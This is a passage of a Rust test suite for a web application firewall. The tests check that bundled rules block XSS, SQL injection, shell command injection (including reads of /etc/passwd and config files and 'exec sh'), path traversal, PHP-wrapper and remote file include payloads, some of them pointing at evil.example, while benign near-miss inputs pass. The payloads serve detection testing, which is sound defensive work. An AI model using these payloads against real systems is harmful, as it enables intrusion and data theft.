                String::from_utf8_lossy(body)
            );
        }

        let mut cookie_hdr = HeaderMap::new();
        cookie_hdr.insert(
            "cookie",
            "q=%3Cimg%20src%3Dx%20onerror%01%3Dalert(1)%3E"
                .parse()
                .expect("header value"),
        );
        let cookie_outcome = evaluate_bundled_request(Method::GET, "/search", &cookie_hdr, b"");
        assert_eq!(
            cookie_outcome.blocked.as_ref().map(|b| b.rule.as_str()),
            Some("event-handlers")
        );

        // Near-miss benign inputs (TAB in query, UTF-8 multibyte query, prose with
        // `online=true`, and multiline JSON with LF/TAB) must keep passing.
        for (method, uri, headers, body) in [
            (
                Method::GET,
                "/search?q=hello%09world&status=online%3Dtrue",
                HeaderMap::new(),
                b"".as_slice(),
            ),
            (
                Method::GET,
                "/search?q=%E6%97%A5%E6%9C%AC%E8%AA%9E%E6%A4%9C%E7%B4%A2",
                HeaderMap::new(),
                b"".as_slice(),
            ),
            (
                Method::POST,
                "/search",
                json,
                b"{\n\t\"q\": \"normal search\"\n}".as_slice(),
            ),
        ] {
            let outcome = evaluate_bundled_request(method, uri, &headers, body);
            assert!(outcome.blocked.is_none(), "{uri} must keep passing");
        }
    }

    #[test]
    fn bundled_rules_cover_artex_blind_sqli_cookie_shell_and_double_extension_gaps() {
        let mut form = HeaderMap::new();
        form.insert(
            "content-type",
            "application/x-www-form-urlencoded".parse().unwrap(),
        );
        let mut json = HeaderMap::new();
        json.insert("content-type", "application/json".parse().unwrap());

        // 1. Blind SQLi bare quote probes, && numeric predicates, literal LIKE,
        //    BETWEEN/IN/DIV/XOR predicates, and header targets.
        for (method, uri, headers, body, expected_rule) in [
            (
                Method::GET,
                "/vulnerabilities/sqli_blind/?id=1%27&Submit=Submit",
                HeaderMap::new(),
                b"".as_slice(),
                "numeric-id-quote-probe",
            ),
            (
                Method::GET,
                "/vulnerabilities/sqli_blind/?id=1%27%27&Submit=Submit",
                HeaderMap::new(),
                b"".as_slice(),
                "numeric-id-quote-probe",
            ),
            (
                Method::GET,
                "/vulnerabilities/sqli_blind/?id=1%27)&Submit=Submit",
                HeaderMap::new(),
                b"".as_slice(),
                "numeric-id-quote-probe",
            ),
            (
                Method::GET,
                "/vulnerabilities/sqli_blind/?id=1%5C%27&Submit=Submit",
                HeaderMap::new(),
                b"".as_slice(),
                "numeric-id-quote-probe",
            ),
            (
                Method::POST,
                "/api/user",
                form.clone(),
                b"user_id=42\"".as_slice(),
                "numeric-id-quote-probe",
            ),
            (
                Method::POST,
                "/api/user",
                json.clone(),
                br#"{"id":"1'"}"#.as_slice(),
                "numeric-id-quote-probe",
            ),
            (
                Method::POST,
                "/api/user",
                json.clone(),
                br#"{"id":"1\""}"#.as_slice(),
                "numeric-id-quote-probe",
            ),
            (
                Method::GET,
                "/vulnerabilities/sqli_blind/?id=1%27%20%26%26%201%3D1",
                HeaderMap::new(),
                b"".as_slice(),
                "pipe-boolean-taunts",
            ),
            (
                Method::GET,
                "/vulnerabilities/sqli_blind/?id=1%27%20%26%26%202%3E1",
                HeaderMap::new(),
                b"".as_slice(),
                "pipe-boolean-taunts",
            ),
            (
                Method::GET,
                "/vulnerabilities/sqli_blind/?id=1%27%20AND%20%27a%27%20LIKE%20%27a%27",
                HeaderMap::new(),
                b"".as_slice(),
                "blind-inference-like",
            ),
            (
                Method::GET,
                "/vulnerabilities/sqli_blind/?id=1%27%20%26%26%20%27a%27%20LIKE%20%27a%27",
                HeaderMap::new(),
                b"".as_slice(),
                "blind-inference-like",
            ),
            (
                Method::GET,
                "/vulnerabilities/sqli_blind/?id=1%27%20AND%201%20BETWEEN%200%20AND%202",
                HeaderMap::new(),
                b"".as_slice(),
                "quote-between-in-predicate",
            ),
            (
                Method::GET,
                "/vulnerabilities/sqli_blind/?id=1%27%20AND%20password%20BETWEEN%20%27a%27%20AND%20%27m%27",
                HeaderMap::new(),
                b"".as_slice(),
                "quote-between-in-predicate",
            ),
            (
                Method::GET,
                "/vulnerabilities/sqli_blind/?id=1%27%20OR%201%20IN%20(1,2)",
                HeaderMap::new(),
                b"".as_slice(),
                "quote-between-in-predicate",
            ),
            (
                Method::GET,
                "/vulnerabilities/sqli_blind/?id=1%27%20AND%201%20DIV%201%3D1",
                HeaderMap::new(),
                b"".as_slice(),
                "quote-between-in-predicate",
            ),
            (
                Method::GET,
                "/vulnerabilities/sqli_blind/?id=1%27%20XOR%200",
                HeaderMap::new(),
                b"".as_slice(),
                "quote-between-in-predicate",
            ),
            // 2. Shell input-redirection reads and mixed quote+glob obfuscations.
            (
                Method::POST,
                "/vulnerabilities/exec/",
                form.clone(),
                b"ip=127.0.0.1%24%28%3C%2Fetc%2Fpasswd%29&Submit=Submit".as_slice(),
                "shell-input-redirection-read",
            ),
            (
                Method::POST,
                "/vulnerabilities/exec/",
                form.clone(),
                b"ip=127.0.0.1%3Bc%27%5Ba%5D%27t+%2Fetc%2Fpasswd&Submit=Submit".as_slice(),
                "shell-quote-obfuscated-command",
            ),
            (
                Method::POST,
                "/vulnerabilities/exec/",
                form.clone(),
                b"ip=127.0.0.1%3B%2Fbin%2Fc%27%5Ba%5D%27t+%2Fetc%2Fpasswd&Submit=Submit".as_slice(),
                "shell-path-glob-execution",
            ),
            // 3. Uploaded double-extension script access.
            (
                Method::GET,
                "/hackable/uploads/shell.php.jpg",
                HeaderMap::new(),
                b"".as_slice(),
                "uploaded-script-access",
            ),
            (
                Method::GET,
                "/uploads/payload.phtml.png",
                HeaderMap::new(),
                b"".as_slice(),
                "uploaded-script-access",
            ),
        ] {
            let outcome = evaluate_bundled_request(method, uri, &headers, body);
            assert_eq!(
                outcome.blocked.as_ref().map(|b| b.rule.as_str()),
                Some(expected_rule),
                "{uri} / {}",
                String::from_utf8_lossy(body)
            );
        }

        // 4. Header-carried SQLi rules (LIKE, BETWEEN/IN, comment-obfuscation).
        for (hdr_name, hdr_val, expected_rule) in [
            (
                "referer",
                "https://evil.example/?x=1' AND 'a' LIKE 'a'",
                "blind-inference-like",
            ),
            (
                "referer",
                "https://evil.example/?x=1' OR 1 IN (1,2)",
                "quote-between-in-predicate",
            ),
            ("x-forwarded-for", "admin'-- select", "comment-obfuscation"),
        ] {
            let mut headers = HeaderMap::new();
            headers.insert(hdr_name, hdr_val.parse().unwrap());
            let outcome = evaluate_bundled_request(Method::GET, "/", &headers, b"");
            assert_eq!(
                outcome.blocked.as_ref().map(|b| b.rule.as_str()),
                Some(expected_rule),
                "{hdr_name}: {hdr_val}"
            );
        }

        // 5. Cookie-carried SQLi, command-injection, LFI, and RFI payloads.
        //    Note: raw `;` delimits separate cookies in RFC 6265, so an in-value
        //    semicolon is sent percent-encoded (`%3B`) while `|`, `&&`, and
        //    `$(...)` stay inside a single cookie value.
        for (cookie_val, expected_rule) in [
            ("id=1'", "numeric-id-quote-probe"),
            ("cmd=127.0.0.1%3Bid", "shell-metacharacters"),
            ("cmd=127.0.0.1|id", "shell-metacharacters"),
            (
                "cmd=127.0.0.1%3Brev%20/etc/passwd",
                "shell-extended-utilities",
            ),
            (
                "cmd=127.0.0.1|c'[a]'t%20/etc/passwd",
                "shell-quote-obfuscated-command",
            ),
            (
                "cmd=127.0.0.1$(</etc/passwd)",
                "cookie-command-substitution",
            ),
            ("page=../../etc/passwd", "dot-dot-slash"),
            ("page=/etc/passwd", "sensitive-system-files"),
            (
                "page=php://filter/convert.base64-encode/resource=index.php",
                "php-wrappers",
            ),
            (
                "page=http://evil.example/shell.txt",
                "remote-url-include-parameter",
            ),
            (
                "page='data://text/plain;base64,PD9waHA='",
                "data-wrapper-include-parameter",
            ),
            (
                "page=/hackable/uploads/shell.php",
                "include-of-uploaded-script",
            ),
        ] {
            let mut headers = HeaderMap::new();
            headers.insert("cookie", cookie_val.parse().unwrap());
            let outcome = evaluate_bundled_request(Method::GET, "/index.php", &headers, b"");
            assert_eq!(
                outcome.blocked.as_ref().map(|b| b.rule.as_str()),
                Some(expected_rule),
                "Cookie: {cookie_val}"
            );
        }

        // 6. Benign near-miss guards must keep passing.
        let mut benign_cookie = HeaderMap::new();
        benign_cookie.insert(
            "cookie",
            "session=abc123; id=42; theme=dark".parse().unwrap(),
        );
        for (method, uri, headers, body) in [
            (
                Method::POST,
                "/api/user",
                json,
                br#"{"id":"42","name":"O'Brien"}"#.as_slice(),
            ),
            (
                Method::GET,
                "/search?name=O%27Brien&height=5%2710%22",
                HeaderMap::new(),
                b"".as_slice(),
            ),
            (
                Method::GET,
                "/items?id=42&page=1",
                benign_cookie,
                b"".as_slice(),
            ),
            (
                Method::GET,
                "/search?q=cats+and+dogs+like+treats",
                HeaderMap::new(),
                b"".as_slice(),
            ),
            (
                Method::GET,
                "/uploads/doc.pl.pdf",
                HeaderMap::new(),
                b"".as_slice(),
            ),
            (
                Method::GET,
                "/uploads/photo.v2.jpg",
                HeaderMap::new(),
                b"".as_slice(),
            ),
            (
                Method::GET,
                "/uploads/archive.tar.gz",
                HeaderMap::new(),
                b"".as_slice(),
            ),
        ] {
            let outcome = evaluate_bundled_request(method, uri, &headers, body);
            assert!(
                outcome.blocked.is_none(),
                "{uri} must keep passing (got {:?})",
                outcome.blocked
            );
        }
    }

    #[test]
    fn bundled_rules_cover_shell_builtins_control_flow_and_preserve_benign() {
        let mut form = HeaderMap::new();
        form.insert(
            "content-type",
            "application/x-www-form-urlencoded".parse().unwrap(),
        );

        // Exact ARTEX round-2 bypass payloads and sibling shell builtin/control-flow shapes.
        for (body, expected_rule) in [
            (b"ip=10.254.250.2%3Bset&Submit=Submit".as_slice(), "shell-builtins"),
            (b"ip=10.254.250.2%3Bexport&Submit=Submit".as_slice(), "shell-builtins"),
            (b"ip=10.254.250.2%3Bdeclare+-x&Submit=Submit".as_slice(), "shell-builtins"),
            (
                b"ip=10.254.250.2%3Bread+a%3Cindex.php%3Bset&Submit=Submit".as_slice(),
                "shell-builtins",
            ),
            (
                b"ip=10.254.250.2%3Bcd+%2F%3Bcd+etc%3Bwhile+read+-r+l%3Bdo+echo+%22%24l%22%3Bdone%3Cpasswd&Submit=Submit".as_slice(),
                "shell-builtins",
            ),
            (
                b"ip=10.254.250.2%3Bwhile+%3A%3Bdo+php+-v%3Bbreak%3Bdone&Submit=Submit".as_slice(),
                "shell-control-flow",
            ),
            (
                b"ip=10.254.250.2%3Bwhile+%3A%3Bdo+php+-r+%27echo+1%3B%27%3Bbreak%3Bdone&Submit=Submit".as_slice(),
                "shell-control-flow",
            ),
            (
                b"ip=10.254.250.2%3Bfor+x+in+1%3Bdo+echo+%24x%3Bdone&Submit=Submit".as_slice(),
                "shell-control-flow",
            ),
            (
                b"ip=10.254.250.2%3Bif+true%3Bthen+id%3Bfi&Submit=Submit".as_slice(),
                "shell-control-flow",
            ),
            (
                b"ip=10.254.250.2%3Beval+%27id%27&Submit=Submit".as_slice(),
                "shell-builtins",
            ),
            (
                b"ip=10.254.250.2%3Bexec+sh&Submit=Submit".as_slice(),
                "shell-builtins",
            ),
            (
                b"ip=10.254.250.2%3Bsource+%2Fetc%2Fprofile&Submit=Submit".as_slice(),
                "shell-builtins",
            ),
            (
                b"ip=10.254.250.2%3B.+%2Fetc%2Fprofile&Submit=Submit".as_slice(),
                "shell-builtins",
            ),
            (
                b"ip=10.254.250.2%3B%28php+-v%29&Submit=Submit".as_slice(),
                "shell-control-flow",
            ),
            (
                b"ip=10.254.250.2%3B%7B+echo+ok%3B+%7D&Submit=Submit".as_slice(),
                "shell-control-flow",
            ),
        ] {
            let outcome = evaluate_bundled_request(Method::POST, "/vulnerabilities/exec/", &form, body);
            assert_eq!(
                outcome.blocked.as_ref().map(|b| b.rule.as_str()),
                Some(expected_rule),
                "{}",
                String::from_utf8_lossy(body)
            );
        }

        // Cookie variants.
        for (cookie_val, expected_rule) in [
            ("cmd=127.0.0.1%3Bset", "shell-builtins"),
            (
                "cmd=127.0.0.1%3Bwhile%20%3A%3Bdo%20php%20-v%3Bbreak%3Bdone",
                "shell-control-flow",
            ),
        ] {
            let mut headers = HeaderMap::new();
            headers.insert("cookie", cookie_val.parse().unwrap());
            let outcome = evaluate_bundled_request(Method::GET, "/", &headers, b"");
            assert_eq!(
                outcome.blocked.as_ref().map(|b| b.rule.as_str()),
                Some(expected_rule),
                "Cookie: {cookie_val}"
            );
        }

        // Benign query parameters and English prose must keep passing.
        for (method, uri, headers, body) in [
            (
                Method::GET,
                "/api/items?set=1&export=csv&source=google&read=true&cd=2&local=ja",
                HeaderMap::new(),
                b"".as_slice(),
            ),
            (
                Method::POST,
                "/feedback",
                form.clone(),
                b"message=Note%3B+set+of+rules+and+read+the+book+before+export+to+PDF.".as_slice(),
            ),
            (
                Method::POST,
                "/feedback",
                form.clone(),
                b"message=First+step%3B+do+not+forget+to+check+the+status.".as_slice(),
            ),
            (
                Method::POST,
                "/feedback",
                form.clone(),
                b"message=All+done+%3C3+and+done+%3C+5+minutes.".as_slice(),
            ),
            (
                Method::POST,
                "/feedback",
                form.clone(),
                b"message=Check+the+source+code+and+command+line+guide.".as_slice(),
            ),
            (
                Method::POST,
                "/feedback",
                form,
                b"message=Music%3B+cd+player+manual+included.".as_slice(),
            ),
        ] {
            let outcome = evaluate_bundled_request(method, uri, &headers, body);
            assert!(
                outcome.blocked.is_none(),
                "{uri} / {} must keep passing (got {:?})",
                String::from_utf8_lossy(body),
                outcome.blocked
            );
        }
    }

    #[test]
    fn bundled_rules_cover_quoted_and_prefix_shell_commands_and_preserve_benign() {
        let mut form = HeaderMap::new();
        form.insert(
            "content-type",
            "application/x-www-form-urlencoded".parse().unwrap(),
        );

        for (body, expected_rule) in [
            (
                b"ip=localhost%3B%27id%27&Submit=Submit".as_slice(),
                "shell-quoted-command",
            ),
            (
                b"ip=localhost%3B%27whoami%27&Submit=Submit".as_slice(),
                "shell-quoted-command",
            ),
            (
                b"ip=localhost%3B%27cat%27+%27%2Fvar%2Fwww%2Fhtml%2Fconfig%2Fconfig.inc.php%27&Submit=Submit"
                    .as_slice(),
                "shell-quoted-command",
            ),
            (
                b"ip=localhost%3B%27id%27+%27-u%27&Submit=Submit".as_slice(),
                "shell-quoted-command",
            ),
            (
                b"ip=localhost%3B%22php%22+%22-v%22&Submit=Submit".as_slice(),
                "shell-quoted-command",
            ),
            (
                b"ip=localhost%7C%27rev%27&Submit=Submit".as_slice(),
                "shell-quoted-command",
            ),
            (
                b"ip=localhost%26%26%22set%22&Submit=Submit".as_slice(),
                "shell-quoted-command",
            ),
            (
                b"ip=localhost%3B%28%27id%27%29&Submit=Submit".as_slice(),
                "shell-quoted-command",
            ),
            (
                b"ip=localhost%3B%27%2Fbin%2Fcat%27+%2Fetc%2Fhostname&Submit=Submit".as_slice(),
                "shell-quoted-command",
            ),
            (
                b"ip=localhost%3B%27i%27%27d%27&Submit=Submit".as_slice(),
                "shell-quote-obfuscated-command",
            ),
            (
                b"ip=localhost%3B%22c%22%22a%22%22t%22+index.php&Submit=Submit".as_slice(),
                "shell-quote-obfuscated-command",
            ),
            (
                b"ip=localhost%3B%27%27%22id%22&Submit=Submit".as_slice(),
                "shell-quote-obfuscated-command",
            ),
            (
                b"ip=localhost%3B+%27i%27d&Submit=Submit".as_slice(),
                "shell-quote-obfuscated-command",
            ),
            (
                b"ip=localhost%3B%24%27id%27&Submit=Submit".as_slice(),
                "shell-quote-obfuscated-command",
            ),
            (
                b"ip=localhost%3B%24%27%5Cx69%5Cx64%27&Submit=Submit".as_slice(),
                "shell-quote-obfuscated-command",
            ),
            (
                b"ip=localhost%3B%3C%2Fvar%2Fwww%2Fhtml%2Fconfig%2Fconfig.inc.php+cat&Submit=Submit"
                    .as_slice(),
                "shell-prefix-command",
            ),
            (
                b"ip=localhost%3B0%3C%2Fvar%2Fwww%2Fhtml%2Fconfig%2Fconfig.inc.php+%27cat%27&Submit=Submit"
                    .as_slice(),
                "shell-prefix-command",
            ),
            (
                b"ip=localhost%3BA%3D1+id&Submit=Submit".as_slice(),
                "shell-prefix-command",
            ),
            (
                b"ip=localhost%3BX%3D1+%27cat%27+%2Fvar%2Fwww%2Fhtml%2Fconfig%2Fconfig.inc.php&Submit=Submit"
                    .as_slice(),
                "shell-prefix-command",
            ),
            (
                b"ip=localhost%3BIFS%3D%2F+read+a%3Cindex.php&Submit=Submit".as_slice(),
                "shell-prefix-command",
            ),
        ] {
            let outcome = evaluate_bundled_request(Method::POST, "/vulnerabilities/exec/", &form, body);
            assert_eq!(
                outcome.blocked.as_ref().map(|b| b.rule.as_str()),
                Some(expected_rule),
                "{}",
                String::from_utf8_lossy(body)
            );
        }

        for (cookie_val, expected_rule) in [
            ("cmd=127.0.0.1%3B%27id%27", "shell-quoted-command"),
            ("cmd=127.0.0.1%3BA%3D1%20id", "shell-prefix-command"),
        ] {
            let mut headers = HeaderMap::new();
            headers.insert("cookie", cookie_val.parse().unwrap());
            let outcome = evaluate_bundled_request(Method::GET, "/", &headers, b"");
            assert_eq!(
                outcome.blocked.as_ref().map(|b| b.rule.as_str()),
                Some(expected_rule),
                "Cookie: {cookie_val}"
            );
        }

        let mut cookie_ok = HeaderMap::new();
        cookie_ok.insert("cookie", "a=1; id=42; theme=dark".parse().unwrap());
        for (method, uri, headers, body) in [
            (
                Method::GET,
                "/search?a=1&x=1+cat+video",
                HeaderMap::new(),
                b"".as_slice(),
            ),
            (
                Method::GET,
                "/api/items?note=alpha%3B+%27hello%27",
                HeaderMap::new(),
                b"".as_slice(),
            ),
            (
                Method::POST,
                "/feedback",
                form,
                b"message=Note%3B+%27example%27+and+%22hello%22+are+quoted.".as_slice(),
            ),
            (Method::GET, "/items?a=1", cookie_ok, b"".as_slice()),
        ] {
            let outcome = evaluate_bundled_request(method, uri, &headers, body);
            assert!(
                outcome.blocked.is_none(),
                "{uri} / {} must keep passing (got {:?})",
                String::from_utf8_lossy(body),
                outcome.blocked
            );
        }
    }

    #[test]
    fn bundled_rules_cover_coreutils_and_recon_commands_and_preserve_prose() {
        let mut form = HeaderMap::new();
        form.insert(
            "content-type",
            "application/x-www-form-urlencoded".parse().unwrap(),
        );

        for (body, expected_rule) in [
            (
                b"ip=localhost%3Barch&Submit=Submit".as_slice(),
                "shell-extended-utilities",
            ),
            (
                b"ip=localhost%3Blogname&Submit=Submit".as_slice(),
                "shell-extended-utilities",
            ),
            (
                b"ip=localhost%3Buptime&Submit=Submit".as_slice(),
                "shell-extended-utilities",
            ),
            (
                b"ip=localhost%3Bdf+-h&Submit=Submit".as_slice(),
                "shell-extended-utilities",
            ),
            (
                b"ip=localhost%3Bdu+-sh+.&Submit=Submit".as_slice(),
                "shell-extended-utilities",
            ),
            (
                b"ip=localhost%3Bss+-tulpn&Submit=Submit".as_slice(),
                "shell-extended-utilities",
            ),
            (
                b"ip=localhost%3Bpstree&Submit=Submit".as_slice(),
                "shell-extended-utilities",
            ),
            (
                b"ip=localhost%3Blsb_release+-a&Submit=Submit".as_slice(),
                "shell-extended-utilities",
            ),
            (
                b"ip=localhost%3Bexpr+1+%2B+1&Submit=Submit".as_slice(),
                "shell-extended-utilities",
            ),
            (
                b"ip=localhost%3Bwho&Submit=Submit".as_slice(),
                "shell-recon-commands",
            ),
            (
                b"ip=localhost%3Bw&Submit=Submit".as_slice(),
                "shell-recon-commands",
            ),
            (
                b"ip=localhost%3Busers&Submit=Submit".as_slice(),
                "shell-recon-commands",
            ),
            (
                b"ip=localhost%3Bgroups&Submit=Submit".as_slice(),
                "shell-recon-commands",
            ),
            (
                b"ip=localhost%3Bfree+-m&Submit=Submit".as_slice(),
                "shell-recon-commands",
            ),
            (
                b"ip=localhost%3Btop+-bn1&Submit=Submit".as_slice(),
                "shell-recon-commands",
            ),
            (
                b"ip=localhost%3Blast+-n+5&Submit=Submit".as_slice(),
                "shell-recon-commands",
            ),
            (
                b"ip=localhost%3Bip+addr&Submit=Submit".as_slice(),
                "shell-recon-commands",
            ),
            (
                b"ip=localhost%3Bip+route&Submit=Submit".as_slice(),
                "shell-recon-commands",
            ),
            (
                b"ip=localhost%3B%27arch%27&Submit=Submit".as_slice(),
                "shell-quoted-command",
            ),
            (
                b"ip=localhost%3B%27who%27&Submit=Submit".as_slice(),
                "shell-quoted-command",
            ),
            (
                b"ip=localhost%3B%27ip%27+a&Submit=Submit".as_slice(),
                "shell-quoted-command",
            ),
        ] {
            let outcome =
                evaluate_bundled_request(Method::POST, "/vulnerabilities/exec/", &form, body);
            assert_eq!(
                outcome.blocked.as_ref().map(|b| b.rule.as_str()),
                Some(expected_rule),
                "{}",
                String::from_utf8_lossy(body)
            );
        }

        // Cookie variant.
        let mut cookie = HeaderMap::new();
        cookie.insert("cookie", "cmd=127.0.0.1%3Barch".parse().unwrap());
        let cookie_outcome = evaluate_bundled_request(Method::GET, "/", &cookie, b"");
        assert_eq!(
            cookie_outcome.blocked.as_ref().map(|b| b.rule.as_str()),
            Some("shell-extended-utilities")
        );

        // Prose and query parameters using common words must keep passing.
        for (method, uri, headers, body) in [
            (
                Method::GET,
                "/api/items?ip=1.2.3.4&free=true&users=5&seq=1&top=10",
                HeaderMap::new(),
                b"".as_slice(),
            ),
            (
                Method::POST,
                "/feedback",
                form.clone(),
                b"message=Hello%3B%0Awho+knows+what+happened.".as_slice(),
            ),
            (
                Method::POST,
                "/feedback",
                form.clone(),
                b"message=Item+1%3B+free+shipping+available.".as_slice(),
            ),
            (
                Method::POST,
                "/feedback",
                form.clone(),
                b"message=Note%3B+users+can+edit+their+profiles.".as_slice(),
            ),
            (
                Method::POST,
                "/feedback",
                form.clone(),
                b"message=Step+1%3B+top+priority+item+first.".as_slice(),
            ),
            (
                Method::POST,
                "/feedback",
                form,
                b"message=Check%3B+last+updated+yesterday.".as_slice(),
            ),
        ] {
            let outcome = evaluate_bundled_request(method, uri, &headers, body);
            assert!(
                outcome.blocked.is_none(),
                "{uri} / {} must keep passing (got {:?})",
                String::from_utf8_lossy(body),
                outcome.blocked
            );
        }
    }

    #[test]
    fn bundled_rules_cover_numeric_arithmetic_sqli_and_preserve_benign_ids() {
        let mut json_hdr = HeaderMap::new();
        json_hdr.insert("content-type", "application/json".parse().unwrap());

        for body in [
            br#"{"id":"5*(1=1)","first_name":"Bob","surname":"Smith"}"#.as_slice(),
            br#"{"id":"5*(1=2)","first_name":"Bob","surname":"Smith"}"#.as_slice(),
            br#"{"id":"(1=1)*5","first_name":"Bob","surname":"Smith"}"#.as_slice(),
            br#"{"id":"5*(1)","first_name":"Bob","surname":"Smith"}"#.as_slice(),
            br#"{"id":"5*0","first_name":"Bob","surname":"Smith"}"#.as_slice(),
            br#"{"id":"5*(user_id>1)","first_name":"Bob","surname":"Smith"}"#.as_slice(),
        ] {
            let outcome = evaluate_bundled_request(
                Method::POST,
                "/vulnerabilities/authbypass/change_user_details.php",
                &json_hdr,
                body,
            );
            assert_eq!(
                outcome.blocked.as_ref().map(|b| b.rule.as_str()),
                Some("numeric-arithmetic-predicate"),
                "{}",
                String::from_utf8_lossy(body)
            );
        }

        let query_outcome =
            evaluate_bundled_request(Method::GET, "/api/user?id=5*(1=1)", &HeaderMap::new(), b"");
        assert_eq!(
            query_outcome.blocked.as_ref().map(|b| b.rule.as_str()),
            Some("numeric-arithmetic-predicate")
        );
        for uri in ["/api/user?id=5%0", "/api/user?id=5%250"] {
            let outcome = evaluate_bundled_request(Method::GET, uri, &HeaderMap::new(), b"");
            assert_eq!(
                outcome.blocked.as_ref().map(|b| b.rule.as_str()),
                Some("numeric-arithmetic-predicate"),
                "{uri}"
            );
        }

        // Benign IDs (numeric, hyphenated, UUID, date) and arithmetic without comparisons pass.
        for (method, uri, headers, body) in [
            (
                Method::POST,
                "/api/user",
                json_hdr.clone(),
                br#"{"id":"42","first_name":"Bob","surname":"Smith"}"#.as_slice(),
            ),
            (
                Method::POST,
                "/api/order",
                json_hdr.clone(),
                br#"{"order_id":"100-200","status":"open"}"#.as_slice(),
            ),
            (
                Method::POST,
                "/api/item",
                json_hdr,
                br#"{"id":"550e8400-e29b-41d4-a716-446655440000"}"#.as_slice(),
            ),
            (
                Method::GET,
                "/search?q=5*(1%2B2)&date=2026-12-26",
                HeaderMap::new(),
                b"".as_slice(),
            ),
            (
                Method::GET,
                "/api/user?id=42%20Smith",
                HeaderMap::new(),
                b"".as_slice(),
            ),
            (
                Method::GET,
                "/api/item?item_id=123%2C456",
                HeaderMap::new(),
                b"".as_slice(),
            ),
        ] {
            let outcome = evaluate_bundled_request(method, uri, &headers, body);
            assert!(
                outcome.blocked.is_none(),
                "{uri} / {} must keep passing (got {:?})",
                String::from_utf8_lossy(body),
                outcome.blocked
            );
        }
    }

    #[test]
    fn bundled_rules_cover_json_sqli_boolean_column_comments_and_sequelize_sqlite_errors() {
        let config = config::parse(include_str!("../../rules.example.yaml"))
            .expect("example configuration must parse");
        let mut json_hdr = HeaderMap::new();
        json_hdr.insert(
            "content-type",
            "application/json".parse().expect("header value"),
        );
        let login_uri: Uri = "/rest/user/login".parse().expect("valid URI");
        let source = "198.51.100.9".parse().expect("valid IP");

        for (body, expected_rule) in [
            (
                br#"{"email":"\u0027 OR 1--","password":"x"}"#.as_slice(),
                "quote-boolean-comment-taunts",
            ),
            (
                br#"{"email":"\u0027) OR 1--","password":"x"}"#.as_slice(),
                "quote-boolean-comment-taunts",
            ),
            (
                br#"{"email":"\u0027 OR true--","password":"x"}"#.as_slice(),
                "quote-boolean-comment-taunts",
            ),
            (
                br#"{"email":"\u0027 OR NOT 0--","password":"x"}"#.as_slice(),
                "quote-boolean-comment-taunts",
            ),
            (
                br#"{"email":"\u0027 OR id IS 15--","password":"x"}"#.as_slice(),
                "quote-column-predicate-comment",
            ),
            (
                br#"{"email":"\u0027 OR role=\u0027accounting\u0027--","password":"x"}"#.as_slice(),
                "quote-column-predicate-comment",
            ),
            (
                br#"{"email":"\u0027 OR email IS NOT NULL--","password":"x"}"#.as_slice(),
                "quote-column-predicate-comment",
            ),
            (
                br#"{"email":"\u0027 OR id=15#","password":"x"}"#.as_slice(),
                "quote-column-predicate-comment",
            ),
        ] {
            let state = crate::protection::ProtectionState::new();
            let view = RequestView::with_body_decoding(
                &Method::POST,
                &login_uri,
                &json_hdr,
                body,
                source,
                true,
            );
            let outcome = evaluate(&config, &view, Some(&state));
            assert_eq!(
                outcome.blocked.as_ref().map(|b| b.rule.as_str()),
                Some(expected_rule),
                "{}",
                String::from_utf8_lossy(body)
            );
        }

        for benign in [
            br#"{"email":"alice.o-brien@example.com","password":"correct-horse-battery-staple"}"#
                .as_slice(),
            br#"{"note":"Alice's plan or 1 item -- confirmed","status":"ok"}"#.as_slice(),
            br#"{"note":"We don't know if id is 15 yet","status":"draft"}"#.as_slice(),
            br#"{"args":["--port","8080"],"role":"customer"}"#.as_slice(),
        ] {
            let state = crate::protection::ProtectionState::new();
            let view = RequestView::with_body_decoding(
                &Method::POST,
                &login_uri,
                &json_hdr,
                benign,
                source,
                true,
            );
            let outcome = evaluate(&config, &view, Some(&state));
            assert!(
                outcome.blocked.is_none(),
                "benign JSON {} must pass (got {:?})",
                String::from_utf8_lossy(benign),
                outcome.blocked
            );
        }

        for error_body in [
            b"<h1>App (Express ^4.22.1)</h1><h2>500 SequelizeDatabaseError: SQLITE_ERROR: near \"bbb\": syntax error</h2>".as_slice(),
            br#"{"error":{"code":"SQLITE_ERROR","message":"syntax error"}}"#.as_slice(),
            b"at Query.formatError (/app/node_modules/sequelize/lib/dialects/sqlite/query.js:185:27)".as_slice(),
        ] {
            let outcome = evaluate_bundled_response(&config, "/rest/user/login", error_body);
            assert_eq!(
                outcome.blocked.as_ref().map(|b| b.rule.as_str()),
                Some("sql-error-message"),
                "{}",
                String::from_utf8_lossy(error_body)
            );
        }

        let benign_docs = evaluate_bundled_response(
            &config,
            "/docs/errors",
            b"<p>How to handle SQLITE_ERROR codes in Node.js Sequelize migrations</p>",
        );
        assert!(benign_docs.blocked.is_none(), "error guide prose must pass");
    }

    #[test]
    fn bundled_sqli_rules_cover_quote_boolean_sandwiches_glob_and_preserve_benign() {
        let config = config::parse(include_str!("../../rules.example.yaml"))
            .expect("example configuration must parse");
        let mut json_hdr = HeaderMap::new();
        json_hdr.insert(
            "content-type",
            "application/json".parse().expect("header value"),
        );
        let login_uri: Uri = "/rest/user/login".parse().expect("valid URI");
        let source = "198.51.100.9".parse().expect("valid IP");
        for (body, expected_rule) in [
            (
                br#"{"email":"' OR 1 OR '","password":"x"}"#.as_slice(),
                "quote-boolean-literal-taunts",
            ),
            (
                br#"{"email":"\u0027 OR 1 OR \u0027","password":"x"}"#.as_slice(),
                "quote-boolean-literal-taunts",
            ),
            (
                br#"{"email":"') OR 1 OR ('","password":"x"}"#.as_slice(),
                "quote-boolean-literal-taunts",
            ),
            (
                br#"{"email":"' OR NOT 0 OR '","password":"x"}"#.as_slice(),
                "quote-boolean-literal-taunts",
            ),
            (
                br#"{"email":"' OR true OR '","password":"x"}"#.as_slice(),
                "quote-boolean-literal-taunts",
            ),
            (
                br#"{"email":"' OR 1 AND 1 OR '","password":"x"}"#.as_slice(),
                "quote-boolean-literal-taunts",
            ),
            (
                br#"{"email":"' OR email IS NOT NULL OR '","password":"x"}"#.as_slice(),
                "quote-column-predicate-sandwich",
            ),
            (
                br#"{"email":"' OR role='accounting' OR '","password":"x"}"#.as_slice(),
                "quote-column-predicate-sandwich",
            ),
            (
                br#"{"email":"' OR id=15 OR '","password":"x"}"#.as_slice(),
                "quote-column-predicate-sandwich",
            ),
            (
                br#"{"email":"' OR email GLOB 'a*' OR '","password":"x"}"#.as_slice(),
                "blind-inference-like",
            ),
            (
                br#"{"email":"' OR email GLOB 'jim*' OR '","password":"x"}"#.as_slice(),
                "blind-inference-like",
            ),
            (
